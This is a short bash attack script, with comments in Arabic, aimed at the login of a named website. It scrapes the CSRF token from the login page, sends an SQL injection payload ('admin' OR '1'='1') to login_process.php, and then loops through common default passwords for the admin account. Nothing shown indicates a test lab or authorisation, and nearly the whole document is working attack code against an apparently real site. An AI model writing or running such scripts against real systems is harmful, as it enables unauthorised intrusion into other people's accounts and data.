#!/bin/bash
SITE="https://mohamed-saad-elmomaiz.com"

echo "=== 1. سحب صفحة الدخول واستخراج الـ CSRF Token ==="
curl -s -c cookies.txt -A "Mozilla/5.0" "$SITE/login.php" > login.html
# نستخرج قيمة التوكن
CSRF=$(grep -oE 'name="csrf_token"\s+value="[^"]+"' login.html | cut -d'"' -f4 | head -1)
echo "التوكن اللي لقيناه: $CSRF"
if [ -z "$CSRF" ]; then
    echo "ما لقينا توكن، راح نجرب بدون توكن."
fi
echo ""

echo "=== 2. ضربة SQL Injection على login_process.php ==="
# نرسل الطلب مع الكوكي والتوكن
RESP=$(curl -s -b cookies.txt -A "Mozilla/5.0" -X POST "$SITE/login_process.php" \
  --data-urlencode "username=admin' OR '1'='1" \
  --data-urlencode "password=admin" \
  --data-urlencode "csrf_token=$CSRF")
echo "الرد:"
echo "$RESP" | head -c 500
echo -e "\n"

echo "=== 3. تجربة كلمات مرور افتراضية على المعالج ==="
for pass in "admin" "123456" "password" "12345678" "Admin@123" "01000000000"; do
    echo "--- admin / $pass ---"
    R=$(curl -s -b cookies.txt -A "Mozilla/5.0" -X POST "$SITE/login_process.php" \
      --data-urlencode "username=admin" \
      --data-urlencode "password=$pass" \
      --data-urlencode "csrf_token=$CSRF")
    echo "$R" | head -c 150
    echo -e "\n"
done
